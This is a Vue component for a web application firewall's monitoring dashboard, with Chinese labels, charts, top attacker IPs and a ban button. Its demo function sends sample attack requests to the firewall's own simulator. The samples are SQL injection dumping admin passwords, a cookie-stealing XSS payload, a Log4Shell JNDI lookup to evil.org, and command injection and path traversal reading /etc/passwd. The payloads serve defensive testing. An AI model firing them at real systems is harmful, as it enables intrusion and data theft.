<script setup lang="ts">
import { ref, computed, onMounted, onUnmounted } from 'vue'
import type { DashboardOverview } from '@/types'
import { api, fmtNum } from '@/api/client'
import { toast } from '@/composables/useToast'
import TrendAreaChart from '@/components/TrendAreaChart.vue'
import AttackDonutChart from '@/components/AttackDonutChart.vue'

const currentHours = ref(6)
const overview = ref<DashboardOverview | null>(null)
const demoRunning = ref(false)
let pollTimer: ReturnType<typeof setInterval> | null = null

const driverLabelMap: Record<string, string> = {
  mysql: 'MySQL 关系型批量引擎',
  sqlite_sharded: 'SQLite 按天分片 (WAL+折叠)',
  clickhouse: 'ClickHouse 列式引擎',
  victorialogs: 'VictoriaLogs 高速引擎',
}

const maxIPCount = computed(() => overview.value?.top_attack_ips?.[0]?.count || 1)
const maxHostCount = computed(() => overview.value?.top_attacked_hosts?.[0]?.count || 1)

async function loadOverview() {
  try {
    overview.value = await api<DashboardOverview>(`/api/v1/dashboard/overview?hours=${currentHours.value}`)
  } catch (err: any) {
    toast(err.message || '加载态势大屏失败', 'error')
  }
}

function switchHours(hrs: number) {
  currentHours.value = hrs
  loadOverview()
}

async function quickBanIP(ip: string) {
  try {
    await api('/api/v1/waf/dynamic-bans', {
      method: 'POST',
      body: { ip, ttl_sec: 3600, reason: 'DASHBOARD-BAN' },
    })
    toast(`已将 ${ip} 加入动态封禁池 (1 小时)`)
    loadOverview()
  } catch (err: any) {
    toast(err.message, 'error')
  }
}

async function runDemoBurst() {
  demoRunning.value = true
  try {
    const samples = [
      {
        client_ip: '198.51.100.42',
        host: 'shop.demo.local',
        method: 'GET',
        uri: "/api/goods?id=1' UNION SELECT 1,username,password FROM admin_users--",
        headers: { 'User-Agent': 'Mozilla/5.0' },
        record_to_db: true,
      },
      {
        client_ip: '203.0.113.19',
        host: 'portal.demo.local',
        method: 'GET',
        uri: '/search?q=<svg/onload=alert(document.cookie)>',
        headers: { 'User-Agent': 'Mozilla/5.0' },
        record_to_db: true,
      },
      {
        client_ip: '192.0.2.77',
        host: 'api.demo.local',
        method: 'POST',
        uri: '/api/cmd',
        headers: { 'User-Agent': '${jndi:ldap://evil.org/exp}' },
        body: 'cmd=;cat /etc/passwd',
        record_to_db: true,
      },
      {
        client_ip: '198.51.100.99',
        host: 'shop.demo.local',
        method: 'GET',
        uri: '/static/../../../../etc/passwd',
        headers: { 'User-Agent': 'sqlmap/1.8.2' },
        record_to_db: true,
      },
      {
        client_ip: '203.0.113.205',
        host: 'admin.demo.local',
        method: 'GET',
        uri: '/.git/config',
        headers: { 'User-Agent': 'nuclei - Open-source project' },
        record_to_db: true,
      },
    ]
    for (const s of samples) {
      await api('/api/v1/waf/simulate', { method: 'POST', body: s })
    }
    toast('已注入 5 类典型 Web 攻击演练报文，正在刷新大屏指标！')
    setTimeout(loadOverview, 650)
  } catch (err: any) {
    toast(err.message, 'error')
  } finally {
    demoRunning.value = false
  }
}

onMounted(() => {
  loadOverview()
  pollTimer = setInterval(loadOverview, 10000)
})

onUnmounted(() => {
  if (pollTimer) clearInterval(pollTimer)
})
</script>

<template>
  <div v-if="!overview" class="empty-state">加载实时安全态势数据中...</div>
  <div v-else>
    <div class="alert-banner">
      <div>
        <strong>架构运行状态：</strong>
        数据面动态模块
        <span v-if="overview.module_stats?.connected" class="badge badge-success">
          <span class="dot dot-green"></span>
          已挂载在线 (规则版本 #{{ overview.module_stats.rule_version }})
        </span>
        <span v-else class="badge badge-warning">
          <span class="dot dot-amber"></span>
          待挂载 Linux Nginx 模块（当前可用在线仿真测试全链路）
        </span>
        &nbsp;·&nbsp; 主数据库：
        <span class="badge badge-info">{{ (overview.database_driver || 'sqlite').toUpperCase() }}</span>
        &nbsp;·&nbsp; 日志引擎：
        <span class="badge badge-info">{{ driverLabelMap[overview.log_driver] || overview.log_driver }}</span>
        &nbsp;·&nbsp; 证书自动续签：
        <span class="badge" :class="overview.cert_auto_renew_on ? 'badge-success' : 'badge-muted'">
          {{ overview.cert_auto_renew_on ? '已开启' : '未启用 (可选)' }}
        </span>
      </div>
      <div style="display: flex; gap: 8px">
        <button class="btn btn-sm btn-primary" :disabled="demoRunning" @click="runDemoBurst">
          {{ demoRunning ? '演练流量注入中...' : '⚡ 一键发送模拟攻击演练' }}
        </button>
        <button class="btn btn-sm" @click="loadOverview">刷新数据</button>
      </div>
    </div>

    <div class="grid-4" style="margin-bottom: 16px">
      <div class="card kpi-card">
        <div class="kpi-label">
          <span>今日请求总量</span>
          <span class="badge badge-info">实时 QPS: {{ fmtNum(overview.current_qps) }}</span>
        </div>
        <div class="kpi-val" style="color: #60a5fa">{{ fmtNum(overview.today_requests) }}</div>
        <div class="kpi-sub">内存预聚合 1 分钟级时间序列</div>
      </div>

      <div class="card kpi-card">
        <div class="kpi-label">
          <span>今日恶意拦截 (Block)</span>
          <span class="badge badge-danger">403 阻断</span>
        </div>
        <div class="kpi-val" style="color: #f87171">{{ fmtNum(overview.today_blocked) }}</div>
        <div class="kpi-sub">高频 CC 已自动内存折叠防雪崩</div>
      </div>

      <div class="card kpi-card">
        <div class="kpi-label">
          <span>观察模式命中 (Monitor)</span>
          <span class="badge badge-warning">仅记录不阻断</span>
        </div>
        <div class="kpi-val" style="color: #fbbf24">{{ fmtNum(overview.today_monitored) }}</div>
        <div class="kpi-sub">用于新规则上线观察排查误报</div>
      </div>

      <div class="card kpi-card">
        <div class="kpi-label">
          <span>动态封禁池 & 托管站点</span>
          <span class="badge badge-purple">共享内存生效</span>
        </div>
        <div class="kpi-val" style="color: #c084fc">
          {{ fmtNum(overview.active_bans_count) }}
          <span style="font-size: 14px; color: var(--text-muted); font-weight: 400">
            个封禁 IP / {{ fmtNum(overview.managed_sites_count) }} 站点
          </span>
        </div>
        <div class="kpi-sub">支持免 Reload 秒级拉黑与解封</div>
      </div>
    </div>

    <div class="grid-chart" style="margin-bottom: 16px">
      <div class="card">
        <div class="card-header">
          <div class="card-title">📈 业务流量与 WAF 攻击拦截趋势</div>
          <div class="tabs" style="margin-bottom: 0">
            <button
              v-for="hrs in [1, 6, 24]"
              :key="hrs"
              class="tab-btn"
              :class="{ active: currentHours === hrs }"
              @click="switchHours(hrs)"
            >
              近 {{ hrs }} 小时
            </button>
          </div>
        </div>
        <TrendAreaChart :series="overview.trend_series" />
      </div>

      <div class="card">
        <div class="card-header">
          <div class="card-title">🛡️ 攻击威胁类型分布</div>
        </div>
        <AttackDonutChart :items="overview.attack_breakdown" />
      </div>
    </div>

    <div class="grid-2">
      <div class="card">
        <div class="card-header">
          <div class="card-title">🔥 Top 10 攻击源 IP（支持一键加入动态封禁池）</div>
        </div>
        <div v-if="!overview.top_attack_ips?.length" class="empty-state">暂无攻击源 IP 记录</div>
        <div v-for="item in overview.top_attack_ips" :key="item.key" class="rank-row">
          <div class="rank-meta">
            <span class="mono">{{ item.key }}</span>
            <span style="display: flex; align-items: center; gap: 8px">
              <span class="mono" style="color: #f87171">{{ fmtNum(item.count) }} 次</span>
              <button class="btn btn-sm btn-danger" @click="quickBanIP(item.key)">封禁</button>
            </span>
          </div>
          <div class="rank-bar-bg">
            <div
              class="rank-bar-fill"
              :style="{
                width: `${Math.max(4, Math.round((item.count / maxIPCount) * 100))}%`,
                background: 'linear-gradient(90deg, #ef4444, #f97316)',
              }"
            ></div>
          </div>
        </div>
      </div>

      <div class="card">
        <div class="card-header">
          <div class="card-title">🌐 Top 10 受攻击目标站点域名</div>
        </div>
        <div v-if="!overview.top_attacked_hosts?.length" class="empty-state">暂无受攻击站点统计</div>
        <div v-for="item in overview.top_attacked_hosts" :key="item.key" class="rank-row">
          <div class="rank-meta">
            <span class="mono">{{ item.key }}</span>
            <span class="mono" style="color: var(--text-muted)">{{ fmtNum(item.count) }} 次命中</span>
          </div>
          <div class="rank-bar-bg">
            <div
              class="rank-bar-fill"
              :style="{ width: `${Math.max(4, Math.round((item.count / maxHostCount) * 100))}%` }"
            ></div>
          </div>
        </div>
      </div>
    </div>
  </div>
</template>
